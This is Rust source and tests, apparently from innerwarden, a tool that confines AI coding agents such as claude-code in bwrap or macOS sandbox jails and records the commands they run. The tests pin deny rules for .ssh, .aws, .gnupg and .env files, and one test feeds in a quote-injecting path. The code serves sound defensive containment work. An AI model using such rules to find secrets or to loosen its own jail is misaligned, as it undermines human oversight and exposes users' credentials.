    /// Of the commands [`count_contained_run`] counts, the ones the hook
    /// recorded as allowed by a per-agent rule the host decided: labelled
    /// `trust_source=host` with a host decision, recommended `allow`, decided
    /// by the type or the instance layer (a profile's deny decides there too,
    /// and is not one). Their number, and each (decision, command hash) pair
    /// once, sorted, at most `MAX_HOST_DECISIONS`. The hash is of the text the
    /// node holds for the command.
    pub fn host_allowances_in(
        graph: &innerwarden_graph::Graph,
        instance_id: &str,
        started_ms: u64,
        ended_ms: u64,
    ) -> (
        u32,
        Vec<innerwarden_agent_guard::identity::HostDecisionClaim>,
    ) {
        use innerwarden_agent_guard::identity::{
            is_decision_id, HostDecisionClaim, HOST_TRUST_SOURCE, MAX_HOST_DECISIONS,
        };
        use sha2::{Digest, Sha256};
        let session = format!("session:{}", super::JAIL_SESSION);
        let ran: std::collections::HashSet<&str> = graph
            .edges
            .iter()
            .filter(|e| e.kind == "ran" && e.from == session)
            .map(|e| e.to.as_str())
            .collect();
        let mut allowances: u32 = 0;
        let mut claims = std::collections::BTreeSet::new();
        for node in graph.nodes.iter().filter(|n| n.kind == "command") {
            let attr = |key: &str| node.attrs.get(key).map(String::as_str);
            let ours = match attr("instance_id") {
                Some(labelled) => labelled == instance_id,
                None => ran.contains(node.id.as_str()),
            };
            let in_window = attr("recorded_at_ms")
                .and_then(|ms| ms.parse::<u64>().ok())
                .is_some_and(|at| (started_ms..=ended_ms).contains(&at));
            let Some(decision) = attr("host_decision").filter(|id| is_decision_id(id)) else {
                continue;
            };
            let allowed = attr("trust_source") == Some(HOST_TRUST_SOURCE)
                && attr("recommendation") == Some("allow")
                && matches!(attr("deciding_layer"), Some("agent_type" | "instance"));
            if !ours || !in_window || !allowed {
                continue;
            }
            allowances = allowances.saturating_add(1);
            let digest = Sha256::digest(node.label.as_bytes());
            claims.insert(HostDecisionClaim {
                decision_id: decision.to_string(),
                command_sha256: digest.iter().map(|b| format!("{b:02x}")).collect(),
            });
        }
        let claims: Vec<HostDecisionClaim> = claims.into_iter().take(MAX_HOST_DECISIONS).collect();
        (allowances, claims)
    }

    /// The report of an ended identified run, or `None`.
    ///
    /// Without `--identity` this is `None` and `read_graph` is never called:
    /// a jail launched without the flag reads no new file and sends nothing.
    pub fn contained_run_report_for(
        args: &super::ContainArgs,
        instance_id: &str,
        started_ms: u64,
        ended_ms: u64,
        read_graph: impl FnOnce() -> JailGraph,
    ) -> Option<serde_json::Value> {
        use innerwarden_agent_guard::identity::{
            contained_run_report, ContainedRun, JailGraphState,
        };
        if !args.identity {
            return None;
        }
        let (graph, (commands, last_ms), (host_allowances, host_decisions)) = match read_graph() {
            JailGraph::Absent => (JailGraphState::Absent, (0, None), (0, Vec::new())),
            JailGraph::Unreadable(_) => (JailGraphState::Unreadable, (0, None), (0, Vec::new())),
            JailGraph::Read(g) => (
                JailGraphState::Read,
                count_contained_run(&g, instance_id, started_ms, ended_ms),
                host_allowances_in(&g, instance_id, started_ms, ended_ms),
            ),
        };
        contained_run_report(&ContainedRun {
            instance_id,
            started_ms,
            ended_ms,
            graph,
            commands,
            last_ms,
            host_allowances,
            host_decisions: &host_decisions,
        })
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn args(child: &[&str]) -> ContainArgs {
        ContainArgs {
            agent: "claude-code".into(),
            mode: Mode::Monitor,
            allow_net: true,
            any_port: false,
            allow_ports: vec![],
            allow_sockets: vec![],
            project: PathBuf::from("/home/dev/proj"),
            dry_run: false,
            setup_only: false,
            child: child.iter().map(|s| s.to_string()).collect(),
            extra_rw: vec![],
            extra_ro: vec![],
            extra_ro_sources: vec![],
            extra_ro_links: vec![],
            extra_ro_unheld: vec![],
            deny_read: DEFAULT_DENY_READ.iter().map(|s| s.to_string()).collect(),
            identity: false,
            writable_user_bin: false,
            start: innerwarden_agent_guard::profiles::JailStart::Always,
            hide_home: vec![],
            openclaw_held: Vec::new(),
            pass_env: vec![],
        }
    }

    fn inputs(child: &[&str]) -> JailInputs {
        JailInputs {
            args: args(child),
            home: PathBuf::from("/home/dev"),
            tmpdir: PathBuf::from("/tmp"),
            iw_binary: PathBuf::from("/home/dev/.local/bin/innerwarden"),
            agent_binary: None,
            worktree: None,
            usr_merged: true,
            stdin_is_tty: true,
            existing_paths: vec![
                PathBuf::from("/home/dev/.claude"),
                PathBuf::from("/home/dev/.config"),
                PathBuf::from("/home/dev/.cache"),
                PathBuf::from("/home/dev/.gitconfig"),
                // .ssh EXISTS on the host - must still never be bound:
                PathBuf::from("/home/dev/.ssh"),
            ],
            iw_config_real: PathBuf::from("/home/dev/.config/innerwarden"),
            iw_config_shown: vec![],
            iw_config_link: false,
            iw_config_left: false,
            linked_masks: vec![],
            linked_missing: vec![],
            linked_denies: vec![],
            hidden_targets: vec![],
            left: vec![],
            deny_paths: vec![
                // a resolved project .env FILE (masked with /dev/null, not tmpfs)
                DenyPath {
                    abs: PathBuf::from("/home/dev/proj/.env"),
                    is_dir: false,
                },
                // a resolved secrets/ DIRECTORY (masked with tmpfs)
                DenyPath {
                    abs: PathBuf::from("/home/dev/proj/secrets"),
                    is_dir: true,
                },
            ],
            info_fd: None,
            record_fd: None,
            key_fd: None,
            profiles_marker_fd: None,
            posture_fd: None,
            connect_ports: None,
            records_dirs: vec![],
            autostart_dirs: vec![],
            autostart_missing: vec![],
            autostart_files: vec![],
            autostart_missing_files: vec![],
            user_bin_dirs: vec![],
            child_env: vec![],
            close_userns: false,
            // A plain jail on a host that takes the terminal filter.
            seccomp_fd: Some(launch::DRY_RUN_SECCOMP_FD),
            hide_paths: vec![],
            hide_denies: vec![],
            hide_links: vec![],
            // A host whose `/etc/resolv.conf` is a file of its own.
            resolv_conf: None,
            gate_instance: None,
            claude_views: vec![PathBuf::from("/home/dev/.claude")],
            claude_hook_files: vec![],
            project_guard_files: vec![],
            claude_host_dir: PathBuf::from("/home/dev/.claude"),
            hook_cli: None,
            jail_writes: vec![],
            bind_fds: vec![],
            record_channel: None,
            own_tmp: None,
            project_claude: None,
        }
    }

    /// Where the launcher keeps the record, the project's record
    /// folder is read-only in the jail, laid right after the project's
    /// bind (so the bind does not cover it), and the launcher's folder with
    /// the socket is read-only at its fixed place, after the `/run` tmpfs.
    /// In the real run the record folder is bound from the descriptor the
    /// launcher opened. Without a channel neither is there.
    ///
    /// FAILS ON REVERT: drop either bind from `build_linux_jail` and the
    /// jail can rewrite or remove the record, or the hook finds no socket.
    #[test]
    fn the_jails_record_folder_is_read_only_where_the_launcher_keeps_it() {
        let windows = |a: &[String], w: [&str; 3]| a.windows(3).position(|x| x == w);
        let mut i = inputs(&["claude"]);
        let plain = build_linux_jail(&i).unwrap().bwrap_args;
        assert!(!plain
            .iter()
            .any(|a| a.contains(".innerwarden") || a.contains("innerwarden-record")));
        i.record_channel = Some(PathBuf::from("/tmp/innerwarden-record-1-0"));
        assert!(places_bound_from_descriptors(&i)
            .iter()
            .any(
                |(at, host, exact)| at == Path::new("/home/dev/proj/.innerwarden")
                    && host == at
                    && *exact
            ));
        let a = build_linux_jail(&i).unwrap().bwrap_args;
        let project = windows(&a, ["--bind", "/home/dev/proj", "/home/dev/proj"]).unwrap();
        let record = windows(
            &a,
            [
                "--ro-bind",
                "/home/dev/proj/.innerwarden",
                "/home/dev/proj/.innerwarden",
            ],
        )
        .expect("the record folder is read-only");
        assert!(record > project, "laid after the project's bind");
        let run = a.windows(2).position(|w| w == ["--tmpfs", "/run"]).unwrap();
        let socket = windows(
            &a,
            [
                "--ro-bind",
                "/tmp/innerwarden-record-1-0",
                crate::jail_record::JAIL_RECORD_DIR,
            ],
        )
        .expect("the socket folder is in the jail");
        assert!(socket > run, "after the /run tmpfs");
        i.bind_fds = vec![(PathBuf::from("/home/dev/proj/.innerwarden"), 42)];
        let held = build_linux_jail(&i).unwrap().bwrap_args;
        assert!(windows(&held, ["--ro-bind-fd", "42", "/home/dev/proj/.innerwarden"]).is_some());
    }

    /// The whole bwrap argument vector of today's jail, one token per line.
    /// Written before the identity flag existed: a jail launched without the
    /// flag must stay byte for byte this. One change since, on purpose: the
    /// terminal filter every jail starts under (`--seccomp`), pinned by
    /// [`the_plain_jail_moved_only_by_its_terminal_filter`].
    #[test]
    fn golden_argv_of_the_jail_without_any_identity_flag() {
        let plan = build_linux_jail(&inputs(&["claude", "--print"])).unwrap();
        assert_eq!(plan.bwrap_args.join("\n"), GOLDEN_ARGV_PLAIN);
        let mut rich = inputs(&["/bin/sh", "-c", "true"]);
        rich.stdin_is_tty = false;
        rich.agent_binary = Some(ResolvedBinary {
            link: PathBuf::from("/home/dev/.local/bin/claude"),
            target_dir: PathBuf::from("/home/dev/.local/share/claude/v1"),
        });
        rich.worktree = Some(Worktree {
            git_dir: PathBuf::from("/home/dev/repo/.git/worktrees/w"),
            common_dir: PathBuf::from("/home/dev/repo/.git"),
        });
        let plan = build_linux_jail(&rich).unwrap();
        assert_eq!(plan.bwrap_args.join("\n"), GOLDEN_ARGV_RICH);
    }

    #[test]
    fn parse_defaults_and_child_capture() {
        let a =
            parse_contain_args(&["--".into(), "claude".into(), "--dangerously".into()]).unwrap();
        assert_eq!(a.agent, "claude-code");
        assert_eq!(a.mode, Mode::Monitor);
        assert!(a.allow_net);
        assert_eq!(a.child, vec!["claude", "--dangerously"]);
        // bare form without `--`
        let b = parse_contain_args(&["claude".into()]).unwrap();
        assert_eq!(b.child, vec!["claude"]);
    }

    #[test]
    fn parse_modes_and_errors() {
        assert_eq!(
            parse_contain_args(&["--enforce".into(), "--".into(), "x".into()])
                .unwrap()
                .mode,
            Mode::Enforce
        );
        // block-review implies (and is not downgraded by) enforce
        assert_eq!(
            parse_contain_args(&[
                "--block-review".into(),
                "--enforce".into(),
                "--".into(),
                "x".into()
            ])
            .unwrap()
            .mode,
            Mode::BlockReview
        );
        assert_eq!(
            parse_contain_args(&["--agent".into(), "cursor".into(), "--".into(), "x".into()]),
            Err(ContainError::UnknownAgent("cursor".into()))
        );
        assert_eq!(parse_contain_args(&[]), Err(ContainError::NoCommand));
        assert!(matches!(
            parse_contain_args(&["--no-net".into(), "--".into(), "x".into()]),
            Err(ContainError::Unsupported(_))
        ));
        // --setup needs no child
        assert!(parse_contain_args(&["--setup".into()]).is_ok());
    }

    #[test]
    fn mode_maps_to_hook_flags() {
        assert_eq!(Mode::Monitor.hook_flags(), (false, true));
        assert_eq!(Mode::Enforce.hook_flags(), (false, false));
        assert_eq!(Mode::BlockReview.hook_flags(), (true, false));
    }

    // POSIX-only: these build a jail plan for a hardcoded POSIX project path
    // (`/home/dev/proj`, `/Users/dev/proj`). On Windows that path is not
    // absolute in the platform's sense, so the safety check rejects it and the
    // test fails for a reason that has nothing to do with what it asserts.
    // They were never gated because the suite had never run on Windows.
    #[cfg(unix)]
    #[test]
    fn linux_shadows_the_secret_dir_and_never_binds_ssh() {
        let plan = build_linux_jail(&inputs(&["claude"])).unwrap();
        let a = &plan.bwrap_args;
        // the innerwarden config dir is SHADOWED with a tmpfs...
        let shadow_idx = a
            .windows(2)
            .position(|w| w[0] == "--tmpfs" && w[1] == "/home/dev/.config/innerwarden")
            .expect("innerwarden config dir must be shadowed");
        // ...and is NEVER bound (no --bind/--ro-bind of it, in either slot).
        assert!(
            !a.iter().any(|x| x == "/home/dev/.config/innerwarden") || a[shadow_idx] == "--tmpfs",
            "the secret dir must only appear as a --tmpfs shadow"
        );
        assert!(
            !a.windows(2)
                .any(|w| (w[0] == "--bind" || w[0] == "--ro-bind")
                    && w[1] == "/home/dev/.config/innerwarden"),
            "innerwarden config dir must never be bound into the jail"
        );
        // NONE of the deny-listed secret dirs may ever be bound, even if they
        // exist on the host (.ssh is in `existing_paths` above) - they stay
        // invisible under the HOME tmpfs.
        for deny in DOTDIR_DENY {
            let p = format!("/home/dev/{deny}");
            assert!(
                !a.windows(3).any(|w| {
                    (w[0] == "--bind" || w[0] == "--ro-bind") && (w[1] == p || w[2] == p)
                }),
                "{deny} must never be bound from the host into the jail"
            );
        }
        // net is shared in v1
        assert!(!a.iter().any(|x| x == "--unshare-net"));
        // guard binary is reachable
        assert!(a
            .windows(2)
            .any(|w| w[0] == "--ro-bind" && w[1] == "/home/dev/.local/bin/innerwarden"));
        // project bound + chdir
        assert!(a
            .windows(2)
            .any(|w| w[0] == "--bind" && w[1] == "/home/dev/proj"));
        assert!(a
            .windows(2)
            .any(|w| w[0] == "--chdir" && w[1] == "/home/dev/proj"));
        // child at the end after the terminator
        // ... through the launcher's own binary, which closes the abstract
        // unix sockets made outside the jail before it runs the child.
        let term = a.iter().position(|x| x == "--").unwrap();
        assert_eq!(
            &a[term + 1..],
            [
                "/home/dev/.local/bin/innerwarden",
                launch::EXEC_VERB,
                "--",
                "claude"
            ]
        );
    }

    #[test]
    fn jail_rejects_project_roots_that_overlap_protected_host_paths() {
        for unsafe_project in [
            "/",
            "/home",
            "/home/dev",
            "/home/dev/.config",
            "/home/dev/.config/innerwarden",
            "/home/dev/.ssh",
        ] {
            let mut input = inputs(&["claude"]);
            input.args.project = PathBuf::from(unsafe_project);
            assert!(
                build_linux_jail(&input).is_err(),
                "Linux jail accepted unsafe project {unsafe_project}"
            );
            assert!(
                build_macos_profile(&input).is_err(),
                "macOS jail accepted unsafe project {unsafe_project}"
            );
        }
    }

    // POSIX-only: these build a jail plan for a hardcoded POSIX project path
    // (`/home/dev/proj`, `/Users/dev/proj`). On Windows that path is not
    // absolute in the platform's sense, so the safety check rejects it and the
    // test fails for a reason that has nothing to do with what it asserts.
    // They were never gated because the suite had never run on Windows.
    #[cfg(unix)]
    #[test]
    fn jail_accepts_a_safe_project_sibling() {
        let mut input = inputs(&["claude"]);
        input.args.project = PathBuf::from("/home/dev/projects/safe");
        input.deny_paths.clear();
        assert!(build_linux_jail(&input).is_ok());
        assert!(build_macos_profile(&input).is_ok());
    }

    // POSIX-only: these build a jail plan for a hardcoded POSIX project path
    // (`/home/dev/proj`, `/Users/dev/proj`). On Windows that path is not
    // absolute in the platform's sense, so the safety check rejects it and the
    // test fails for a reason that has nothing to do with what it asserts.
    // They were never gated because the suite had never run on Windows.
    #[cfg(unix)]
    #[test]
    fn linux_reapplies_protected_masks_after_every_writable_bind() {
        let mut input = inputs(&["claude"]);
        input.worktree = Some(Worktree {
            git_dir: PathBuf::from("/home/dev/repos/main/.git/worktrees/safe"),
            common_dir: PathBuf::from("/home/dev/repos/main/.git"),
        });
        let plan = build_linux_jail(&input).unwrap();
        let args = &plan.bwrap_args;
        let last_writable_bind = args
            .windows(3)
            .enumerate()
            .filter(|(_, w)| w[0] == "--bind")
            .map(|(index, _)| index)
            .max()
            .unwrap();

        for protected in [
            "/home/dev/.config/innerwarden",
            "/home/dev/.ssh",
            "/home/dev/.aws",
            "/home/dev/.gnupg",
        ] {
            let final_mask = args
                .windows(2)
                .enumerate()
                .filter(|(_, w)| w[0] == "--tmpfs" && w[1] == protected)
                .map(|(index, _)| index)
                .max()
                .unwrap_or_else(|| panic!("missing final mask for {protected}"));
            assert!(
                final_mask > last_writable_bind,
                "{protected} mask must be applied after writable binds"
            );
        }
    }

    #[test]
    fn jail_rejects_a_worktree_bind_that_overlaps_secrets() {
        let mut input = inputs(&["claude"]);
        input.worktree = Some(Worktree {
            git_dir: PathBuf::from("/home/dev/.ssh/worktree"),
            common_dir: PathBuf::from("/home/dev/.ssh"),
        });
        assert!(build_linux_jail(&input).is_err());
        assert!(build_macos_profile(&input).is_err());
    }

    // POSIX-only: these build a jail plan for a hardcoded POSIX project path
    // (`/home/dev/proj`, `/Users/dev/proj`). On Windows that path is not
    // absolute in the platform's sense, so the safety check rejects it and the
    // test fails for a reason that has nothing to do with what it asserts.
    // They were never gated because the suite had never run on Windows.
    #[cfg(unix)]
    #[test]
    fn linux_masks_secret_file_with_devnull_and_dir_with_tmpfs() {
        // A tmpfs over a FILE aborts bwrap (ENOTDIR); a file must be masked with a
        // /dev/null bind, a directory with a tmpfs.
        let plan = build_linux_jail(&inputs(&["claude"])).unwrap();
        let a = &plan.bwrap_args;
        // .env is a file -> /dev/null bind
        assert!(
            a.windows(3).any(|w| w[0] == "--ro-bind"
                && w[1] == "/dev/null"
                && w[2] == "/home/dev/proj/.env"),
            "a secret FILE must be masked with a /dev/null bind, not a tmpfs"
        );
        assert!(
            !a.windows(2)
                .any(|w| w[0] == "--tmpfs" && w[1] == "/home/dev/proj/.env"),
            "a secret file must NOT be tmpfs'd (bwrap would abort ENOTDIR)"
        );
        // secrets/ is a dir -> tmpfs
        assert!(
            a.windows(2)
                .any(|w| w[0] == "--tmpfs" && w[1] == "/home/dev/proj/secrets"),
            "a secret DIRECTORY must be masked with a tmpfs"
        );
    }

    // POSIX-only: these build a jail plan for a hardcoded POSIX project path
    // (`/home/dev/proj`, `/Users/dev/proj`). On Windows that path is not
    // absolute in the platform's sense, so the safety check rejects it and the
    // test fails for a reason that has nothing to do with what it asserts.
    // They were never gated because the suite had never run on Windows.
    #[cfg(unix)]
    #[test]
    fn macos_denies_the_resolved_project_secrets() {
        let mut i = inputs(&["claude"]);
        i.home = PathBuf::from("/Users/dev");
        i.iw_config_real = PathBuf::from("/Users/dev/.config/innerwarden");
        i.args.project = PathBuf::from("/Users/dev/proj");
        i.deny_paths = vec![DenyPath {
            abs: PathBuf::from("/Users/dev/proj/.env.local"),
            is_dir: false,
        }];
        let p = build_macos_profile(&i).unwrap().profile;
        assert!(p.contains("(deny file-read* (subpath \"/Users/dev/proj/.env.local\"))"));
        assert!(p.contains("(deny file-write* (subpath \"/Users/dev/proj/.env.local\"))"));
    }

    // POSIX-only: these build a jail plan for a hardcoded POSIX project path
    // (`/home/dev/proj`, `/Users/dev/proj`). On Windows that path is not
    // absolute in the platform's sense, so the safety check rejects it and the
    // test fails for a reason that has nothing to do with what it asserts.
    // They were never gated because the suite had never run on Windows.
    #[cfg(unix)]
    #[test]
    fn linux_env_is_secret_safe() {
        let plan = build_linux_jail(&inputs(&["claude"])).unwrap();
        let env: std::collections::HashMap<_, _> = plan.env.into_iter().collect();
        assert_eq!(
            env["IW_GRAPH_FILE"],
            "/home/dev/proj/.innerwarden/graph.json"
        );
        // M30C-5: never empty. An empty value is no value to the readers,
        // which then read the config in the jail's home, where a program in
        // the jail writes it.
        assert_eq!(env["IW_LLM_CONFIG"], "/dev/null");
        assert_eq!(env["IW_NOTIFY_CONFIG"], "/dev/null");
        assert_eq!(env["IW_SUPPRESS_CONFIG"], "/dev/null");
        let read_by_notify = |value: &str| {
            innerwarden_notify::config_path(|key| match key {
                "IW_NOTIFY_CONFIG" => Some(value.to_string()),
                "HOME" => Some("/home/dev".to_string()),
                _ => None,
            })
        };
        assert_eq!(
            read_by_notify(&env["IW_NOTIFY_CONFIG"]),
            Some(PathBuf::from("/dev/null"))
        );
        assert_eq!(
            read_by_notify(""),
            Some(PathBuf::from("/home/dev/.config/innerwarden/notify.toml")),
            "why the value is never empty"
        );
    }

    // POSIX-only: these build a jail plan for a hardcoded POSIX project path
    // (`/home/dev/proj`, `/Users/dev/proj`). On Windows that path is not
    // absolute in the platform's sense, so the safety check rejects it and the
    // test fails for a reason that has nothing to do with what it asserts.
    // They were never gated because the suite had never run on Windows.
    #[cfg(unix)]
    #[test]
    fn macos_denies_secret_dir_read_and_write_last() {
        let mut i = inputs(&["claude"]);
        i.home = PathBuf::from("/Users/dev");
        i.args.project = PathBuf::from("/Users/dev/proj");
        i.tmpdir = PathBuf::from("/var/folders/xx/T");
        let plan = build_macos_profile(&i).unwrap();
        let p = &plan.profile;
        assert!(p.starts_with("(version 1)\n(deny default)"));
        // the secret dir is read+write denied
        assert!(p.contains("(deny file-read* (subpath \"/Users/dev/.config/innerwarden\"))"));
        assert!(p.contains("(deny file-write* (subpath \"/Users/dev/.config/innerwarden\"))"));
        // deny of the secret dir comes AFTER the allow-read-all (last-wins)
        let allow_all = p.find("(allow file-read*)").unwrap();
        let deny_secret = p
            .find("(deny file-read* (subpath \"/Users/dev/.config/innerwarden\"))")
            .unwrap();
        assert!(
            deny_secret > allow_all,
            "secret deny must come after allow-read-all"
        );
        // ssh/aws/gnupg denied
        for d in [".ssh", ".aws", ".gnupg"] {
            assert!(p.contains(&format!("(deny file-read* (subpath \"/Users/dev/{d}\"))")));
        }
        // project writable
        assert!(p.contains("(allow file-write* (subpath \"/Users/dev/proj\"))"));
        // argv shape
        assert_eq!(plan.argv[0], "/usr/bin/sandbox-exec");
        assert_eq!(plan.argv[1], "-p");
        assert_eq!(plan.argv[3], "--");
        assert_eq!(plan.argv.last().unwrap(), "claude");
    }

    #[test]
    fn sbpl_escaping_cannot_break_out() {
        // a path with a quote + backslash must not terminate the string
        let evil = "/Users/dev/a\"b\\c";
        let esc = sbpl_escape(evil);
        // every `"` in the output is escaped (immediately preceded by a backslash),
        // so a path can never terminate the SBPL string literal.
        assert_eq!(esc, "/Users/dev/a\\\"b\\\\c");
        let bytes: Vec<char> = esc.chars().collect();
        for (i, c) in bytes.iter().enumerate() {
            if *c == '"' {
                assert!(i > 0 && bytes[i - 1] == '\\', "found an unescaped quote");
            }
        }
        // regex escape neutralizes metachars
        let r = sbpl_regex_escape("a.b*c|d");
        assert_eq!(r, "a\\.b\\*c\\|d");
    }

    #[test]
    fn userns_restriction_is_named_only_when_it_will_bite() {
        use std::path::Path;
        let bwrap = Path::new("/usr/bin/bwrap");
        // The measured stock Ubuntu 24.04 host: restricted, no profile.
        let none = UsernsGrant::default();
        let lines = userns_restriction_advice(Some("1\n"), none, bwrap).expect("advice");
        let text = lines.join("\n");
        assert!(
            text.contains("apparmor_restrict_unprivileged_userns"),
            "{text}"
        );
        assert!(
            text.contains("profile bwrap /usr/bin/bwrap flags=(unconfined)"),
            "{text}"
        );
        assert!(text.contains("userns,"), "{text}");
        assert!(
            text.contains("apparmor_parser -r /etc/apparmor.d/bwrap"),
            "{text}"
        );
        assert!(text.contains("Nothing was run"), "{text}");
        // The other fix, the sysctl, after the profile (NEW-20261121).
        let sysctl = text
            .find("sudo sysctl -w kernel.apparmor_restrict_unprivileged_userns=0")
            .expect("the sysctl fix");
        assert!(text.find("apparmor_parser -r").unwrap() < sysctl, "{text}");
        let distro = UsernsGrant {
            distro_profile: true,
            probed: Some(false),
            ..none
        };
        let lines = userns_restriction_advice(Some("1"), distro, bwrap).unwrap();
        assert!(lines
            .iter()
            .any(|line| line.contains("apparmor_restrict_unprivileged_userns=0")));
        assert_eq!(
            lines.last().map(String::as_str),
            Some(RESTRICTION_ADVICE_END)
        );
        // With the profile on disk the jail builds: say nothing.
        let own = UsernsGrant {
            own_profile: true,
            ..none
        };
        assert!(userns_restriction_advice(Some("1"), own, bwrap).is_none());
        // Sysctl off, or absent (every non-Ubuntu kernel): say nothing.
        assert!(userns_restriction_advice(Some("0"), none, bwrap).is_none());
        assert!(userns_restriction_advice(None, none, bwrap).is_none());
        // The profile names the resolved binary, not a guess.
        let other =
            userns_restriction_advice(Some("1"), none, Path::new("/usr/local/bin/bwrap")).unwrap();
        assert!(other
            .join("\n")
            .contains("profile bwrap /usr/local/bin/bwrap"));
    }

    /// NEW-20261018-ai-jail-ready-userns-restricted: a kernel with no AppArmor
    /// restriction can still refuse a user namespace (Debian's
    /// `kernel.unprivileged_userns_clone = 0`, `user.max_user_namespaces = 0`,
    /// a container's policy), and the checks passed there, so the dashboard
    /// said "Ready" and offered the alias. Once bwrap itself was refused, the
    /// first line says why and the rest the step that resolves it; where bwrap
    /// got one, or was not run, nothing is said.
    ///
    /// FAILS ON REVERT: ask only the AppArmor sysctl in `userns_advice` (as
    /// `restriction_advice` did) and a refused bwrap on an unrestricted
    /// kernel is said nothing.
    #[test]
    fn a_refused_user_namespace_is_said_with_its_reason_and_its_step() {
        let bwrap = std::path::Path::new("/usr/bin/bwrap");
        let refused = UsernsGrant {
            probed: Some(false),
            ..UsernsGrant::default()
        };
        // The Debian host: no AppArmor switch, clone off, bwrap refused.
        let said = userns_advice(Some("0\n"), refused, Some("0\n"), Some("63311"), bwrap)
            .expect("the check does not pass where bwrap was refused");
        assert!(
            said[0].contains("kernel.unprivileged_userns_clone = 0"),
            "{said:?}"
        );
        assert!(userns_advice(None, refused, None, None, bwrap).is_some());
        // The AppArmor case is unchanged: its own advice.
        let apparmor = userns_advice(Some("1"), refused, Some("0"), None, bwrap).unwrap();
        assert!(apparmor
            .join("\n")
            .contains("apparmor_restrict_unprivileged_userns"));
        // bwrap got one: the check passes.
        let granted = UsernsGrant {
            probed: Some(true),
            ..UsernsGrant::default()
        };
        assert_eq!(
            userns_advice(Some("0"), granted, Some("0"), Some("0"), bwrap),
            None
        );
        let lines = userns_unavailable_advice(Some(false), Some("0\n"), Some("63311\n"))
            .expect("advice where bwrap was refused");
        assert!(
            lines[0].starts_with("innerwarden contain: this kernel does not let a program")
                && lines[0].contains("kernel.unprivileged_userns_clone = 0"),
            "{lines:?}"
        );
        assert!(lines
            .iter()
            .any(|l| l.trim() == "sudo sysctl -w kernel.unprivileged_userns_clone=1"));
        assert_eq!(
            lines.last().map(String::as_str),
            Some(RESTRICTION_ADVICE_END)
        );
        let lines = userns_unavailable_advice(Some(false), None, Some("0")).unwrap();
        assert!(
            lines[0].contains("user.max_user_namespaces = 0"),
            "{lines:?}"
        );
        assert!(lines
            .iter()
            .any(|l| l.trim() == "sudo sysctl -w user.max_user_namespaces=15000"));
        // Refused, and no switch of the kernel says why: bwrap's own words.
        let lines = userns_unavailable_advice(Some(false), Some("1"), Some("63311")).unwrap();
        assert!(
            lines[0].contains("bwrap could not make a user namespace here"),
            "{lines:?}"
        );
        assert!(lines
            .iter()
            .any(|l| l.contains("bwrap --unshare-user --ro-bind / / true")));
        // Granted, or never run: nothing claimed, whatever the switches read.
        assert_eq!(
            userns_unavailable_advice(Some(true), Some("0"), Some("0")),
            None
        );
        assert_eq!(userns_unavailable_advice(None, Some("0"), Some("0")), None);
    }

    /// Root without `CAP_SYS_ADMIN` (a container started without it): bwrap
    /// as uid 0 asks for no user namespace and dies on the jail's other
    /// namespaces with an error that names neither the cause nor a way out
    /// (measured: `bwrap: Creating new namespace failed: Operation not
    /// permitted`). The launcher says why and runs nothing. Root that keeps
    /// the capability, any other account, and a status with no readable
    /// `CapEff` are never said to refuse. FAILS ON REVERT of the capability
    /// check (root with every capability refused) or of the advice (root
    /// without it let through to bwrap's error).
    #[test]
    fn root_without_sys_admin_is_said_before_bwrap_and_nothing_else_is() {
        // As read in a container started without CAP_SYS_ADMIN: bit 21 off.
        let status = "Name:\tinnerwarden\nUid:\t0\t0\t0\t0\nCapInh:\t0000000000000000\n\
                      CapPrm:\t000001ffffdfffff\nCapEff:\t000001ffffdfffff\n\
                      CapBnd:\t000001ffffdfffff\n";
        let lines = root_without_sys_admin_advice(0, Some(status)).expect("advice for root");
        assert!(
            lines[0].starts_with("innerwarden contain: this runs as root without CAP_SYS_ADMIN")
                && lines[0].contains("the jail cannot be built"),
            "{lines:?}"
        );
        assert!(
            lines
                .iter()
                .any(|l| l.contains("an account other than root")),
            "{lines:?}"
        );
        assert_eq!(
            lines.last().map(String::as_str),
            Some(RESTRICTION_ADVICE_END)
        );
        // Docker's default set: no CAP_SYS_ADMIN either.
        assert!(root_without_sys_admin_advice(0, Some("CapEff:\t00000000a80425fb\n")).is_some());
        // Root with every capability, and with CAP_SYS_ADMIN alone.
        for set in ["000001ffffffffff", "0000000000200000"] {
            assert_eq!(
                root_without_sys_admin_advice(0, Some(&format!("CapEff:\t{set}\n"))),
                None,
                "{set}"
            );
        }
        // Any other account: bwrap makes the jail in a user namespace.
        assert_eq!(
            root_without_sys_admin_advice(1000, Some("CapEff:\t0000000000000000\n")),
            None
        );
        // Nothing measured: never said to refuse.
        assert_eq!(root_without_sys_admin_advice(0, None), None);
        assert_eq!(root_without_sys_admin_advice(0, Some("Name:\tx\n")), None);
        assert_eq!(
            root_without_sys_admin_advice(0, Some("CapEff:\tnot-hex\n")),
            None
        );
    }

    /// Ubuntu 26.04 (live gate of 0.17.0, C4): its own profile for bwrap is
    /// loaded and grants a user namespace, and `contain` refused anyway and
    /// printed a second profile named `bwrap` that replaced it. What bwrap
    /// got when run decides, whatever the files: granted is nothing said,
    /// refused is advice even with our profile on disk. A dry run goes by the
    /// files, the distribution's included. Refused with the distribution's
    /// profile on disk for this bwrap, the advice loads that one and never
    /// writes another. FAILS ON REVERT of the probe (the 26.04 host refused)
    /// or of the distribution's profile in the advice.
    #[test]
    fn what_bwrap_got_decides_and_the_distributions_profile_is_never_shadowed() {
        use std::path::Path;
        let bwrap = Path::new("/usr/bin/bwrap");
        let distro = UsernsGrant {
            distro_profile: true,
            ..UsernsGrant::default()
        };
        // 26.04: the distribution's profile loaded, bwrap got one.
        let ran = UsernsGrant {
            probed: Some(true),
            ..distro
        };
        assert!(userns_restriction_advice(Some("1"), ran, bwrap).is_none());
        // A dry run, nothing run: the distribution's profile on disk counts.
        assert!(userns_restriction_advice(Some("1"), distro, bwrap).is_none());
        // Refused with the distribution's profile on disk: load that one.
        let refused = UsernsGrant {
            probed: Some(false),
            ..distro
        };
        let text = userns_restriction_advice(Some("1"), refused, bwrap)
            .expect("advice")
            .join("\n");
        assert!(
            text.contains("sudo apparmor_parser -r /etc/apparmor.d/bwrap-userns-restrict"),
            "{text}"
        );
        assert!(!text.contains("profile bwrap"), "no second profile: {text}");
        assert!(!text.contains("tee /etc/apparmor.d/bwrap"), "{text}");
        // Refused with our own profile on disk (not loaded): said.
        let own_refused = UsernsGrant {
            probed: Some(false),
            own_profile: true,
            ..UsernsGrant::default()
        };
        assert!(userns_restriction_advice(Some("1"), own_refused, bwrap).is_some());
        // The distribution's profile attaches to /usr/bin/bwrap only: another
        // bwrap gets ours.
        let elsewhere =
